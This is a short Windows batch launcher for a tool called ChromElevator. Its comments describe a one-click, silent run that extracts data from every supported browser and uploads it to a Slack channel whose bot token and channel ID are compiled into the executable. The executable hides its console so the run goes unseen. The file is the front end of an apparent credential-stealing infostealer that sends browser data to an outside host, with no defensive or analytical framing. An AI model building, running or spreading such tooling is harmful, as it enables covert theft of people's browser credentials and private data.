@echo off
setlocal

:: =============================================================================
:: ChromElevator - one-click launcher
::
:: Double-click this file to extract data from every supported browser and
:: upload it to the Slack channel compiled into chromelevator.exe.
::
:: The launcher is silent: chromelevator.exe hides its own console window and
:: prints nothing. The extracted data lands in the "output" folder next to
:: this file.
::
:: Build first with make.bat, passing the Slack credentials:
::   make.bat -t xoxb-... -c C0123456789
:: =============================================================================

cd /d "%~dp0"

if not exist "chromelevator.exe" (
    echo.
    echo [-] chromelevator.exe not found.
    echo     Run make.bat first to build it.
    echo.
    pause
    exit /b 1
)

:: A new console is created for the child, which then hides it.
start "" chromelevator.exe
exit /b 0